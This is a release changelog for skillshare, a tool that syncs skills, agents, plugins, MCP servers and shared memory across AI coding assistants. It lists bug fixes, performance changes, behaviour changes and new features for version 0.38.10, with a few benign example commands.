* **mcp:** resolve main repository path for Claude disabled switches ([#2313](https://github.com/runkids/skillshare/issues/2313)) ([a2ea760](https://github.com/runkids/skillshare/commit/a2ea76061d7a53eac69fb529d2b87c974bf02140))
* **memory:** count aliased project guidance once ([5f30fb7](https://github.com/runkids/skillshare/commit/5f30fb7bcf814ed75fd8f35162b857edff574c92))
* **plugin:** confirm servers an update adds and name new components ([#2358](https://github.com/runkids/skillshare/issues/2358)) ([ae36e6a](https://github.com/runkids/skillshare/commit/ae36e6aa2a764e4197d098282fefe7506f2a4f73))
* **plugin:** keep checking and syncing when a source is unavailable ([#2212](https://github.com/runkids/skillshare/issues/2212)) ([0ca6f2b](https://github.com/runkids/skillshare/commit/0ca6f2b70481c396a5be3bcc83d2e5e75c1ac202)), refs [#1865](https://github.com/runkids/skillshare/issues/1865)
* **plugin:** match a project-scoped Claude plugin through a symlinked project path ([#2294](https://github.com/runkids/skillshare/issues/2294)) ([0c86087](https://github.com/runkids/skillshare/commit/0c8608725b8719d6e5ead4df415db24e9aa7599f))
* **plugin:** propagate bundle failures in combined update previews ([#1738](https://github.com/runkids/skillshare/issues/1738)) ([bab0173](https://github.com/runkids/skillshare/commit/bab0173ce43184f0913d89d6e3a3521c7874649a))
* **plugin:** reinstall Claude Code plugins on same-version content updates ([#2168](https://github.com/runkids/skillshare/issues/2168)) ([12d1bdc](https://github.com/runkids/skillshare/commit/12d1bdc3b9954dfe619c9611c516beabcbc0a98e))
* **plugin:** report missing plugin name and available plugins on add ([#2264](https://github.com/runkids/skillshare/issues/2264)) ([d34c450](https://github.com/runkids/skillshare/commit/d34c450154f1dea8b67710733809b39f1e6e6c00))
* **plugin:** report skipped vendor MCP files during unpack ([#2184](https://github.com/runkids/skillshare/issues/2184)) ([a0e3a41](https://github.com/runkids/skillshare/commit/a0e3a4122571ff43a30e41397158442f7709157a))
* **plugin:** show local edit refusals in update and remove previews ([#1749](https://github.com/runkids/skillshare/issues/1749)) ([9a1a9a4](https://github.com/runkids/skillshare/commit/9a1a9a40b7155621a304061f990c5b93fa4cce11))
* **plugin:** suggest only plugins the requested targets can add ([#2271](https://github.com/runkids/skillshare/issues/2271)) ([cc2da5b](https://github.com/runkids/skillshare/commit/cc2da5bae12891cecddc6bb1a45298b6ae3fc212))
* **plugins:** update an OpenCode account's plugins in its own folder ([#2397](https://github.com/runkids/skillshare/issues/2397)) ([732589a](https://github.com/runkids/skillshare/commit/732589ad70bd621df40be6a1b70ac1fbaf68ed67))
* **project:** preview the registration change in project --dry-run ([#2224](https://github.com/runkids/skillshare/issues/2224)) ([c58843b](https://github.com/runkids/skillshare/commit/c58843b50bb8337c22a399a4879372cbb4be13e7))
* **project:** say copied in the project sync summary for copy-mode targets ([#2203](https://github.com/runkids/skillshare/issues/2203)) ([d3bfd65](https://github.com/runkids/skillshare/commit/d3bfd65439959f93c533a927f52a160ea626d9e2)), refs [#1734](https://github.com/runkids/skillshare/issues/1734)
* **projects:** clear extra targets that only a local override had ([#1657](https://github.com/runkids/skillshare/issues/1657)) ([83f4326](https://github.com/runkids/skillshare/commit/83f4326131e3f3cf6f3239f27a46629c8a99b961))
* **projects:** reject shared projects that only load with local overrides ([#1679](https://github.com/runkids/skillshare/issues/1679)) ([737bfb9](https://github.com/runkids/skillshare/commit/737bfb9069f341b3f2ea3927c6368957b2832d7e))
* **project:** stop renames that change which skills or agents reach a project ([#2265](https://github.com/runkids/skillshare/issues/2265)) ([b93f47f](https://github.com/runkids/skillshare/commit/b93f47fa105d4f74c50b3faa3e1b3c3b7711fc3a)), refs [#1924](https://github.com/runkids/skillshare/issues/1924)
* **project:** use preview wording in project remove --dry-run output ([#2218](https://github.com/runkids/skillshare/issues/2218)) ([6484dfb](https://github.com/runkids/skillshare/commit/6484dfb08bb292e85346cbb10e60f404623c09d2)), refs [#1804](https://github.com/runkids/skillshare/issues/1804)
* **pull:** merge managed ignore rules and first-pull install records ([#2236](https://github.com/runkids/skillshare/issues/2236)) ([2d2ccbf](https://github.com/runkids/skillshare/commit/2d2ccbf7c0896531820da9c9b5218cab87a765cf)), refs [#1642](https://github.com/runkids/skillshare/issues/1642)
* **push:** suggest pulling only when Git reports missing commits ([#2237](https://github.com/runkids/skillshare/issues/2237)) ([ddc482c](https://github.com/runkids/skillshare/commit/ddc482c46b497b31a01df8ad0b2050a2b3de3905)), refs [#1720](https://github.com/runkids/skillshare/issues/1720)
* **schema:** accept the metadata analyzer in audit.enabled_analyzers ([#2211](https://github.com/runkids/skillshare/issues/2211)) ([9150f2b](https://github.com/runkids/skillshare/commit/9150f2bf5a58a23718e9ea712cdd9cb9d8f352d7))
* **search:** ask which skills to install from a whole repository ([#2319](https://github.com/runkids/skillshare/issues/2319)) ([c2f9138](https://github.com/runkids/skillshare/commit/c2f9138eedc7b57305b309dd52fa1fe57a354944))
* **search:** audit picked skills with the configured threshold and rules ([#2253](https://github.com/runkids/skillshare/issues/2253)) ([18c64b4](https://github.com/runkids/skillshare/commit/18c64b49c042963660f674ba23b51ffbdd8ee926))
* **search:** install only the skill a hub entry names ([#2312](https://github.com/runkids/skillshare/issues/2312)) ([a80c781](https://github.com/runkids/skillshare/commit/a80c78116de96bed1c8d4202118b005a5280fa7a))
* **search:** install only what update keeps of a repository's root skill ([#2317](https://github.com/runkids/skillshare/issues/2317)) ([e20eb57](https://github.com/runkids/skillshare/commit/e20eb5738aacc42242cf5f200214f48b27a932ba))
* **search:** keep the pinned ref of github.com entries in an SSH hub ([#2339](https://github.com/runkids/skillshare/issues/2339)) ([d59c655](https://github.com/runkids/skillshare/commit/d59c655e96751461c5538afce7eb9f6fae6c50b5))
* **server:** expand ~ in source link paths ([#2322](https://github.com/runkids/skillshare/issues/2322)) ([ea379ca](https://github.com/runkids/skillshare/commit/ea379cafa95a6c409c8f798bcdae8d932664b0fb))
* **server:** let the first pull work after adding a remote ([#2306](https://github.com/runkids/skillshare/issues/2306)) ([e62eebe](https://github.com/runkids/skillshare/commit/e62eebeb4e07cde1d508106e91f54f69807c52d3))
* **server:** log dashboard audit rules changes to operations log ([#2130](https://github.com/runkids/skillshare/issues/2130)) ([f434c40](https://github.com/runkids/skillshare/commit/f434c408abaa6a61ab8477911e1a28f966900f7a))
* **server:** resolve nested skills by relative path when pruning ([#2198](https://github.com/runkids/skillshare/issues/2198)) ([fcf9fc0](https://github.com/runkids/skillshare/commit/fcf9fc05604fdcd27a1a7bb56b862d55e6ea11bb))
* **server:** switch to local branches when remote is unreachable ([#2329](https://github.com/runkids/skillshare/issues/2329)) ([282128b](https://github.com/runkids/skillshare/commit/282128bbcba86aeda3d28592eb8f1e2bbd62744b))
* **status:** count agents the way discovery does in status and doctor ([#2227](https://github.com/runkids/skillshare/issues/2227)) ([ed2459e](https://github.com/runkids/skillshare/commit/ed2459efb86678a08cf53b86ff38ac6e76b410d5))
* **sync:** copy a skill again when a file's executable bit changes ([#2287](https://github.com/runkids/skillshare/issues/2287)) ([37026d0](https://github.com/runkids/skillshare/commit/37026d069884de75ad71dd5756ecdba00b9dfb0c))
* **sync:** count shared copy changes once and preview backup read failures ([#2268](https://github.com/runkids/skillshare/issues/2268)) ([fbfd9a5](https://github.com/runkids/skillshare/commit/fbfd9a5d5af0576a77902f78266e08ef3a368d1b))
* **sync:** honor single target names and preserve entries with unreadable restrictions ([#2194](https://github.com/runkids/skillshare/issues/2194)) ([4b90671](https://github.com/runkids/skillshare/commit/4b90671d6298354c80faca7d82fe1920b81d8c00)), refs [#1846](https://github.com/runkids/skillshare/issues/1846)
* **sync:** keep converted extras when agents share their folder ([#1746](https://github.com/runkids/skillshare/issues/1746)) ([13d5b46](https://github.com/runkids/skillshare/commit/13d5b46da45e3b45d0e426dc72232917d7362490))
* **sync:** keep skills and agents of a source folder that cannot be read ([#2277](https://github.com/runkids/skillshare/issues/2277)) ([17b7f72](https://github.com/runkids/skillshare/commit/17b7f727f0bf44c680bd8576dcd13af5874fdd4c))
* **sync:** keep the old copy of a skill that takes over a deleted name ([#2275](https://github.com/runkids/skillshare/issues/2275)) ([381e6f5](https://github.com/runkids/skillshare/commit/381e6f5d37a577c6a656321126742efac9d3e704)), refs [#1891](https://github.com/runkids/skillshare/issues/1891)
* **sync:** keep tracked copy manifests clean across clones ([#2247](https://github.com/runkids/skillshare/issues/2247)) ([b9daa99](https://github.com/runkids/skillshare/commit/b9daa994c78094831f72f849109e1b57ee952df5)), refs [#2245](https://github.com/runkids/skillshare/issues/2245)
* **sync:** keep unrelated live external links during forced pruning ([#2183](https://github.com/runkids/skillshare/issues/2183)) ([02ba65b](https://github.com/runkids/skillshare/commit/02ba65bc55444b58113b3df8847740ee0bee7cfd))
* **sync:** keep updating prefixed copies made by older releases ([#2235](https://github.com/runkids/skillshare/issues/2235)) ([95150a1](https://github.com/runkids/skillshare/commit/95150a1956c7fa612e038a7196cb0ccb1e71ec74))
* **sync:** leave unchanged target manifests untouched ([#2246](https://github.com/runkids/skillshare/issues/2246)) ([70a43a7](https://github.com/runkids/skillshare/commit/70a43a7ea6cc19c2b8b7787ded29052a1ebf2e0a)), refs [#1750](https://github.com/runkids/skillshare/issues/1750)
* **sync:** link tracked repos with a top-level skill under standard naming ([#2272](https://github.com/runkids/skillshare/issues/2272)) ([2fe31e3](https://github.com/runkids/skillshare/commit/2fe31e3654dc370becc9ce431291aed3ea872d39)), refs [#2165](https://github.com/runkids/skillshare/issues/2165)
* **sync:** log a failed agent sync as `error` when other targets take no agents ([#1629](https://github.com/runkids/skillshare/issues/1629)) ([a727b33](https://github.com/runkids/skillshare/commit/a727b33c7c1c352c135488754b845df9f6af51cb)), refs [#1483](https://github.com/runkids/skillshare/issues/1483)
* **sync:** match skill and agent targets against account --agent identity ([#2352](https://github.com/runkids/skillshare/issues/2352)) ([d6b06e7](https://github.com/runkids/skillshare/commit/d6b06e78ac2cc4499047680a2610be4654895717))
* **sync:** preserve edited skill copies during source updates ([#2186](https://github.com/runkids/skillshare/issues/2186)) ([be17b83](https://github.com/runkids/skillshare/commit/be17b833c6f08143f8cc4bc9f8a4961944f6668f))
* **sync:** preserve edited skill copies when their source disappears ([#2190](https://github.com/runkids/skillshare/issues/2190)) ([07853f6](https://github.com/runkids/skillshare/commit/07853f6d9f86cbf5eab5a27fc5292f80e49b5a4d))
* **sync:** preserve local execute permission removals on copy upgrades ([#2337](https://github.com/runkids/skillshare/issues/2337)) ([9562ece](https://github.com/runkids/skillshare/commit/9562ece01bb44e454dc780cdb7df6ac94beb36fc))
* **sync:** reject colliding agent outputs before changing a target ([#2260](https://github.com/runkids/skillshare/issues/2260)) ([486df82](https://github.com/runkids/skillshare/commit/486df829168687ac03220a45486c39c735058b03)), refs [#1454](https://github.com/runkids/skillshare/issues/1454)
* **sync:** repair links and instructions after renaming `.skillshare` to `skillshare` ([#1737](https://github.com/runkids/skillshare/issues/1737)) ([27b7082](https://github.com/runkids/skillshare/commit/27b70822de96bee14e0ddbe758f8194140b562fe))
* **sync:** report files blocked by a local file in extras previews ([#1670](https://github.com/runkids/skillshare/issues/1670)) ([163f62e](https://github.com/runkids/skillshare/commit/163f62e5a264a056a8a6c3401b164ba0ffa8bafe))
* **sync:** report missing registered projects in JSON output ([#1557](https://github.com/runkids/skillshare/issues/1557)) ([e9d0df9](https://github.com/runkids/skillshare/commit/e9d0df9e71202899be5ef6ecfe5da2ed7f7b715d))
* **sync:** resolve symlinked extras source and target folders ([#2330](https://github.com/runkids/skillshare/issues/2330)) ([f20f1b0](https://github.com/runkids/skillshare/commit/f20f1b08ed9e43d67139742e043d702d621d7028))
* **sync:** show copies a naming change will refresh in the dry run ([#1588](https://github.com/runkids/skillshare/issues/1588)) ([bcf545a](https://github.com/runkids/skillshare/commit/bcf545a1faa76fa7f188a5fd52c40f9865338be8)), refs [#1441](https://github.com/runkids/skillshare/issues/1441)
* **sync:** skip agents with incompatible tools fields for OpenCode ([#2205](https://github.com/runkids/skillshare/issues/2205)) ([a7929df](https://github.com/runkids/skillshare/commit/a7929dfed8400b6b2da8ca35386776ef940cac19))
* **sync:** skip missing MCP and hooks project folders ([#2197](https://github.com/runkids/skillshare/issues/2197)) ([814a3cd](https://github.com/runkids/skillshare/commit/814a3cde5dd1a25aee7753f3f1aa45132b547fc6)), refs [#1860](https://github.com/runkids/skillshare/issues/1860)
* **sync:** skip only the skill with a broken link in copy mode ([#2266](https://github.com/runkids/skillshare/issues/2266)) ([839a11c](https://github.com/runkids/skillshare/commit/839a11c57859489b11d4e2782f5bbeca1355bf11)), refs [#1891](https://github.com/runkids/skillshare/issues/1891)
* **target:** allow plugin and MCP cleanup after removing an account ([#2209](https://github.com/runkids/skillshare/issues/2209)) ([6a098a4](https://github.com/runkids/skillshare/commit/6a098a4ed46de5b611f0adf425e67f8cfb0d190f)), refs [#1975](https://github.com/runkids/skillshare/issues/1975)
* **target:** detach agents when the last target using them is removed ([#1676](https://github.com/runkids/skillshare/issues/1676)) ([2c8fb26](https://github.com/runkids/skillshare/commit/2c8fb26360b906cdb5c6d27b147c2f38d4e90b14))
* **target:** reject a target name alongside remove --all ([#2230](https://github.com/runkids/skillshare/issues/2230)) ([3220544](https://github.com/runkids/skillshare/commit/32205444836797120d5d6bbb1f6db13530af3a00)), refs [#2207](https://github.com/runkids/skillshare/issues/2207)
* **targets:** follow the folder variables of Claude, Codex, Pi and other tools ([#2234](https://github.com/runkids/skillshare/issues/2234)) ([eb6a2ca](https://github.com/runkids/skillshare/commit/eb6a2ca7621d75820f9b3d0d668e09f66a8037a1)), refs [#1908](https://github.com/runkids/skillshare/issues/1908)
* **targets:** rename mux to xum and refuse names the CLI cannot use ([#2396](https://github.com/runkids/skillshare/issues/2396)) ([4e7761e](https://github.com/runkids/skillshare/commit/4e7761e6d936d906a868124e82413cc9c8f94549))
* **textdiff:** stop semantic cleanup cutting diff lines in half ([#2196](https://github.com/runkids/skillshare/issues/2196)) ([34170e3](https://github.com/runkids/skillshare/commit/34170e3dbbce47a656169e48c9557d353992c3c5))
* **toggle:** reject unknown names on enable ([#2283](https://github.com/runkids/skillshare/issues/2283)) ([f4e8f52](https://github.com/runkids/skillshare/commit/f4e8f52c32a33fbcf69d1e39b34e92e6118d5dc7)), refs [#1730](https://github.com/runkids/skillshare/issues/1730)
* **trash:** accept kind after trash list and reject extra args ([#2292](https://github.com/runkids/skillshare/issues/2292)) ([cb8e3e5](https://github.com/runkids/skillshare/commit/cb8e3e5798a26f490bb746fd3cfbc7383af3a868))
* **trash:** keep restored skills independent of their former plugin ([#2270](https://github.com/runkids/skillshare/issues/2270)) ([08ccd9c](https://github.com/runkids/skillshare/commit/08ccd9c1ec7d1ccf4659b4dd1b660dc859f04dc9)), refs [#1854](https://github.com/runkids/skillshare/issues/1854)
* **trash:** log trash delete and backup cleanup ([#2400](https://github.com/runkids/skillshare/issues/2400)) ([5b61825](https://github.com/runkids/skillshare/commit/5b61825bcfc0806b55c92b2c36cc275dc35f6123))
* **trash:** restore and delete links whose names start with a dash ([#1716](https://github.com/runkids/skillshare/issues/1716)) ([7eb745a](https://github.com/runkids/skillshare/commit/7eb745ab5347999d224f9dc0ec4dc75851a482d2))
* **ui:** ask before dismissing unsaved add and install drafts ([#2179](https://github.com/runkids/skillshare/issues/2179)) ([0b49463](https://github.com/runkids/skillshare/commit/0b49463544d9e4d8e696102782f339ea73bd6245))
* **ui:** ask before leaving pages with unsaved edits ([#2181](https://github.com/runkids/skillshare/issues/2181)) ([80cfc63](https://github.com/runkids/skillshare/commit/80cfc63f5f5cbab7623e33d3183947d877075e80))
* **ui:** change only the edited lines when saving a skill ([53d83c0](https://github.com/runkids/skillshare/commit/53d83c097b0629b195f14caec025fd7786de5f0d))
* **ui:** change only the edited lines when saving a skill ([e70369c](https://github.com/runkids/skillshare/commit/e70369c099ea2c8a6f5d9c09317c451754544f7d))
* **ui:** distinguish Git recovery from missing installs ([#2327](https://github.com/runkids/skillshare/issues/2327)) ([658ef6b](https://github.com/runkids/skillshare/commit/658ef6b875b018deb29d154f4ee67756e90a85ac))
* **ui:** drop the star reminder from the Dashboard ([e53ae10](https://github.com/runkids/skillshare/commit/e53ae1080471b1af73c2200c9e634a79019b061a))
* **ui:** end the uninstall film on what the user gets back ([3953582](https://github.com/runkids/skillshare/commit/39535823a01d422570b370a6f2c2c4824351ab22))
* **ui:** install only the skill a hub entry names ([#2304](https://github.com/runkids/skillshare/issues/2304)) ([08f0867](https://github.com/runkids/skillshare/commit/08f08679f68e0da7f17cfcd8c56e551136c9d0da))
* **ui:** install the same skill as the terminal for a hub entry ([#2314](https://github.com/runkids/skillshare/issues/2314)) ([aea8bd1](https://github.com/runkids/skillshare/commit/aea8bd1721ddab050f1dc0ca6bd71c1f82e9a18b))
* **ui:** keep Playful sync shadows and sortable header capitals ([#2388](https://github.com/runkids/skillshare/issues/2388)) ([c61eb7e](https://github.com/runkids/skillshare/commit/c61eb7e0b21e6ee2affb161c1bc9718c1532fb43))
* **ui:** keep previews steady while files are ticked ([467a05a](https://github.com/runkids/skillshare/commit/467a05ada6107a3adeb913b790a944d6e6d1619c))
* **ui:** keep the Hooks sync box and target list short ([#2204](https://github.com/runkids/skillshare/issues/2204)) ([390bd0e](https://github.com/runkids/skillshare/commit/390bd0ee0a38e08ef397aa7068665a4b61719aa0))
* **ui:** keep the MCP sync box and check note short ([#2195](https://github.com/runkids/skillshare/issues/2195)) ([756821a](https://github.com/runkids/skillshare/commit/756821a543b75947bdc93dd2f6914f14c5da4b0f))
* **ui:** let the Track this repo animation use the full width ([bc2d6ef](https://github.com/runkids/skillshare/commit/bc2d6ef8098c2e46a2184638c19d310b61496373))
* **ui:** make the strict audit profile block HIGH findings ([#2297](https://github.com/runkids/skillshare/issues/2297)) ([f8a5268](https://github.com/runkids/skillshare/commit/f8a5268e57812b390a69c20af8045ecbca38ec8d))
* **ui:** only reuse a dashboard with matching project and trusted origins ([#2188](https://github.com/runkids/skillshare/issues/2188)) ([10be69e](https://github.com/runkids/skillshare/commit/10be69e6f144c307953ce8087ea4295a814c287d))
* **ui:** reject stale dashboard file edits ([#2175](https://github.com/runkids/skillshare/issues/2175)) ([b3fe6e5](https://github.com/runkids/skillshare/commit/b3fe6e516b3ffb56ed53dfb1eba8bfe87c5e6f3b))
* **ui:** reload a tab that was open during an update ([#2401](https://github.com/runkids/skillshare/issues/2401)) ([769a938](https://github.com/runkids/skillshare/commit/769a938fc9d393083ec2199e8eb8819f1e70ba9f))
* **ui:** say what an MCP's targets and Pi setting mean under its name ([#2180](https://github.com/runkids/skillshare/issues/2180)) ([58b9eff](https://github.com/runkids/skillshare/commit/58b9eff4b1c9799e212f1ee50dfd20ef0afd88fc))
* **ui:** shorten the Extras page subtitle ([e35a8d6](https://github.com/runkids/skillshare/commit/e35a8d640b6f85414f3a5f65f111a27eec7895dd))
* **ui:** show skills a target reads from another target's folder on the relation map ([#2386](https://github.com/runkids/skillshare/issues/2386)) ([b71d5ef](https://github.com/runkids/skillshare/commit/b71d5ef8fa7cb3719665d2dbe1dd1b835f39460d)), refs [#2377](https://github.com/runkids/skillshare/issues/2377)
* **uninstall:** keep disabled skills with --all ([#1634](https://github.com/runkids/skillshare/issues/1634)) ([1f87be0](https://github.com/runkids/skillshare/commit/1f87be0f2566eb025b9031db03d48da23bc977d0))
* **uninstall:** name each skill and its reason in the JSON error ([#1663](https://github.com/runkids/skillshare/issues/1663)) ([c56da2b](https://github.com/runkids/skillshare/commit/c56da2b1d564572a8ba2e37eaba09c11da18c5f3))
* **uninstall:** preserve the install selection in reinstall hints ([#2182](https://github.com/runkids/skillshare/issues/2182)) ([e3c5e41](https://github.com/runkids/skillshare/commit/e3c5e41678c732cc9fd05c3845639444579896ab))
* **uninstall:** remove an agent named twice only once ([#1551](https://github.com/runkids/skillshare/issues/1551)) ([e868b93](https://github.com/runkids/skillshare/commit/e868b93d6b26f5bd174bfe1c23286a7139c759ba))
* **uninstall:** remove and restore a tracked agent repo as a whole ([#2280](https://github.com/runkids/skillshare/issues/2280)) ([bbac05a](https://github.com/runkids/skillshare/commit/bbac05aaa53cab8da67bde764e41cfb1b3c6ac59))
* **update:** expand quoted globs in project mode ([#1693](https://github.com/runkids/skillshare/issues/1693)) ([99c9b2e](https://github.com/runkids/skillshare/commit/99c9b2e3f06057a57156b61127b41c3f9850de12))
* **update:** include folders of skills from a repository when updating everything ([#2178](https://github.com/runkids/skillshare/issues/2178)) ([419489f](https://github.com/runkids/skillshare/commit/419489f72903a970b9a47d8bb4a05de8214b87ce))
* **update:** keep installed skills when SKILL.md becomes a directory ([#2336](https://github.com/runkids/skillshare/issues/2336)) ([fddc77e](https://github.com/runkids/skillshare/commit/fddc77e585e6f16bdcad46a333f3b30e63364589))
* **update:** preserve edits to skills installed from local paths ([#2228](https://github.com/runkids/skillshare/issues/2228)) ([138d765](https://github.com/runkids/skillshare/commit/138d765a268964fc741406dc1d93f9d20fac6baa))
* **update:** skip a discovered skill whose name is already in use in another folder ([#2379](https://github.com/runkids/skillshare/issues/2379)) ([f3f2572](https://github.com/runkids/skillshare/commit/f3f2572859a86f20489ffd63dbe61048fa473984))
* **version:** stop a failed update check from delaying every command ([#2302](https://github.com/runkids/skillshare/issues/2302)) ([f088a61](https://github.com/runkids/skillshare/commit/f088a61dd5b806eec5558e3fbd53abdb3b75678c)), refs [#1930](https://github.com/runkids/skillshare/issues/1930)


### Performance

* **install:** batch metadata writes and cache git tree hashes across discovery installs ([#2155](https://github.com/runkids/skillshare/issues/2155)) ([77802c3](https://github.com/runkids/skillshare/commit/77802c385b506c4f4b8c614415ca5df4a7f8f60f))
* **update:** download only the skills that changed ([#2208](https://github.com/runkids/skillshare/issues/2208)) ([e9ef58a](https://github.com/runkids/skillshare/commit/e9ef58af6517b818e50fe39bd911615757ff3177))

## [0.38.10] - 2026-12-27

### Behavior Changes

#### Check before you update

- **A later `.skillignore` rule wins** — an earlier line such as `!draft-keep` no longer brings back a skill that a later folder rule such as `archive/` hides. The next sync removes such a skill from your tools. Put the `!` line after the folder rule to keep it. (#2100)
- **`update --all` includes local folder installs** — a folder installed with several skills was skipped before. It is now replaced from its source, which overwrites edits you made to its files. (#1639)
- **`trash --all empty` deletes agents too** — it emptied only skills before. (#2134)
- **`--exclude` covers nested skills** — a skill inside another one is now left out as well. (#2103)
- **"Connect all" keeps your instruction files** — the dashboard adds the shared content as a block at the top of a tool's own file instead of replacing the file with a link. Run a sync after you change the shared file. (#2125)
- **Project `unlink` forgets install records** — linking the same folder again leaves its skills unmanaged, so `update` skips them. `trash restore <name>` brings the link back with its records. (#1641)

#### Run once if it applies to you

- **`skillshare sync agents --force`** — if an agent in a target was copied before v0.23.1, or a project agent is itself a link that you now point elsewhere. Sync cannot tell these from your own files, so it keeps them. (#2145)
- **`skillshare sync extras --force`** — if you moved an extras source and the old folder still exists. (#2152)
- **`skillshare hub index`** — if your hub lists skills in a folder with a dot in its name, such as `team.one/guide`. (#1509)
- **Add the hub again** — if you added one in the dashboard with a relative path. (#2148)

#### More commands exit 1

- **Updates** — `update` exits 1 when any skill fails, and `update --dry-run` when a local source is gone. Updating a folder by name is refused when you added a skill to it, also with `--force`. (#1647, #2172, #2158)
- **Installs** — a local folder without skills is refused, also with `--force`. `install --update --name` over a skill that came from elsewhere needs `--force`. A preview of an install from config exits 1 when every skill would be refused. (#2157, #2117, #2111)
- **Removing a target or project** — `target remove`, `project remove` and `project edit` stop when a skills source is missing or empty. `--force` removes anyway. (#1706, #2121, #2124)
- **Projects in use** — a command that changes install records waits for another one to finish, and gives up after about a minute without changing anything. (#1744, #2137)
- **Others** — `commit` and `push` during an unresolved merge, `log` filters without a value, and `ui --port` with an invalid number. (#1503, #2107, #2126)

### New Features

#### Shared memory

- **Search shared memory and hand off a task** — find the relevant passages, prepare a brief within a budget, and preview a handoff before saving it. `extras memory doctor` checks the selected scope. See [Sharing memory](https://skillshare.runkids.cc/docs/how-to/daily-tasks/sharing-memory). (#2125)

```bash
skillshare extras memory recall "build cache" -p
skillshare extras memory brief --query "build cache" --budget 2000 -p
skillshare extras memory handoff build-fix --from "$HOME/task.md" -p
```

#### Installation and integrations

- **Select from a local collection** — `skillshare install ./collection -s pdf -a tutor` installs just the named skill and agent. Without a selector, a local folder still installs as a unit. (#2142)
- **Sync skills to WorkBuddy** — use the `workbuddy` target for `~/.workbuddy/skills` globally or `.workbuddy/skills` in a project. (#1522)

#### Audit and plugin cleanup

- **Review individual audit findings** — accept a single finding in the dashboard. If you maintain your own rules, Settings also lets you switch off all built-in regex rules, including future additions. Check the current setting with `skillshare audit rules builtin`. (#2163, #2140, #2149)
- **Clean up unused plugins** — `skillshare plugin prune --dry-run -g` previews which copies would move to trash. Other projects may still use older versions. (#2147)

### Bug Fixes

#### Protect local work

- **Empty sources** — when a source folder is empty, sync keeps the corresponding skills, agents and extras in place. If a drive is offline, reconnect it before removing the target. Removing one of two targets that share a skills folder leaves the other connected. (#2127, #2132, #2121, #2124, #1544)
- **Removing a target** — a linked skill is copied back in full. If a copy or an unlink fails, the target and its links stay, and a skill in your source is no longer emptied. (#1706, #2099)
- **Files and links** — ordinary sync keeps user-created agent files and extras links. Pruning skips links that replaced managed copies. Detaching a copied extra preserves an identical file that was already there. Switching out of append or prepend mode removes the managed block. An agent converter still replaces a file that has its output's name. (#2145, #2152, #1687, #1567, #1628)
- **Initialization and moves** — `init` only replaces identical copies that will get a link. `move` checks target names after ignore rules change and refuses destinations reserved by another project skill, even with `--force`. (#1569, #1591, #1702)
- **Collect** — a skill group is never replaced, even with `--force`, and unedited copies are skipped after a switch to merge mode. (#1653, #1671)
- **Folder updates** — bulk updates include local folder installs and skip changed packs that would lose skills. A named update protects local additions. Installing over a folder that contains another independent install is refused. (#1639, #2158, #2171, #1640)
- **Recovery** — removals in the same second get separate trash entries. Dashboard trash actions check the selected version. `trash --all` includes agents. Restore stages the backup before moving the original target aside and handles agent-only backups. (#1565, #2171, #1598, #2134, #2072, #2092)
- **Git** — `push` stops for unresolved conflicts or a moved source that would commit deletions. Untracked `.skillignore.local` and `.agentignore.local` stay out of commits. `doctor` warns about nested repositories. (#1503, #1721, #2084, #2113)
- **Extras folders** — `sync extras` leaves an old folder where it is when something else in your config uses it. A broken link at a target is reported instead of deleted. In copy mode, a link to a folder no longer stops the sync. (#2136, #2110, #2066)
- **Projects** — converting targets into a project is refused when a folder would lose or gain skills. Removing a renamed project restores your original files. `project add --scan` leaves submodules out. (#2079, #1625, #2069)

#### Check and update the intended item

- **Linked checkouts** — `check dev` and `update dev` work when you linked a Git checkout with `--name dev --enable`. The exact name wins over `_dev`. Bulk update still skips the checkout. A clean linked branch without a matching origin branch reports `local` and allows a scheduled check to succeed. A failed fetch still reports an error. (#2170, #1698)
- **Local sources** — a skill installed through a directory symlink no longer reports an update immediately after install. In a project, equivalent paths to the same source keep the installed alias when updating in the same group. (#1668, #1729)
- **Project installs** — an install follows a skill moved by a teammate and respects a removed declaration. Concurrent installs preserve both records. The dashboard updates the project lock after a source or version change. (#2120, #2080, #1744, #2104, #2076)
- **Failed installs** — a skill that could not be installed stays listed and is tried again. `uninstall` removes it if you no longer want it. (#2106)
- **Names and options** — `install <name> --update` finds an installed skill by its name or path. `--skill` is applied before `--exclude` and `--name`, and `--into` accepts a trailing slash. A conflict no longer suggests a command that replaces another skill. (#2077, #2103, #2105, #1727)
- **Sources** — GitLab, Azure, CNB and Gitea hosts from your config match with a port. Git errors are recognized in every system language. Tracked repositories with old metadata files update again. (#2102, #2122, #2052)
- **Kinds stay apart** — `--kind agent` with a skill's name is refused, and `backup agents --delete` in a project deletes the project's snapshot. Edited skills that a plugin released are no longer overwritten by `update --all`. (#1501, #1502, #1604)
- **Uninstall and unlink** — a folder and its named child move to trash just once. A batch skips linked roots. Use `skillshare unlink dev` to remove the link `_dev` if no exact entry exists. Reusing a link name no longer gives the new folder the previous project's install records. (#1651, #2156, #2150, #1641)
- **Targets in a skill** — `targets: [cursor]` no longer reaches Muse in a global sync, where the two use different folders. Dashboard changes to an installed skill's targets survive an update. (#1622, #2167)
- **Agent names** — uninstall prefers a typed path over an identical flattened name. If a frontmatter alias is ambiguous, enable and disable list the paths before making changes. Check and update now select the same agents. (#1597, #1664, #1659)
- **Automation** — batch updates report all failed skills and exit 1 on failure. `status` reports missing expected skills. `list` distinguishes an unchecked checkout from one that is current, and sorts by the full install time. `update agents` lists what it skipped. (#1647, #1632, #2112, #2115, #2095)

#### Configuration and integrations

- **Global paths** — the CLI saves relative target paths against the current directory. Use absolute paths or `~/` in the dashboard. Quoted home paths in extras sources expand correctly. (#1656, #2173)
- **Symlink mode** — agents switched to symlink mode get their link, and `diff` reports a pending switch. `doctor` warns when two targets share a folder through a link. (#2083, #2081, #2063)
- **Moves and Git** — `move` updates a `.skillignore` that is a link. `push` finds new files whatever Git is set to show. The dashboard removes the ignore line of an uninstalled project skill. (#2067, #2071, #2075)
- **Setup and checks** — `init --source` saves a full path. Removing a filter that does not exist gives a warning. `doctor` and `check -p` report an unreadable `skills.lock.json`. `extras list` shows the right status for converted files. (#2078, #2094, #2116, #1747)
- **Audit** — help text such as `<id>:<prompt>` is no longer flagged. A rule change that has no effect is refused, and rule changes appear in the log. (#2144, #2056, #2123)
- **Dashboard** — the Config page refuses to overwrite newer changes. Keyboard focus stays in an open dialog and returns to its trigger when closed. (#1631, #2169, #2159)
- **MCP and hooks** — replacing a named MCP import keeps existing targets unless explicitly changed. MCP JSON stays valid on errors. Hook imports record adopted registrations and warn when removal moves trusted Codex hooks. (#2128, #2097, #2154, #2068)
- **MCP servers and Codex agents** — `mcp check --live` works with servers that exit on an unknown first request. Changing one server or audit rule keeps your comments. Agents converted for Codex leave out Claude model names. (#2114, #2082, #2101)
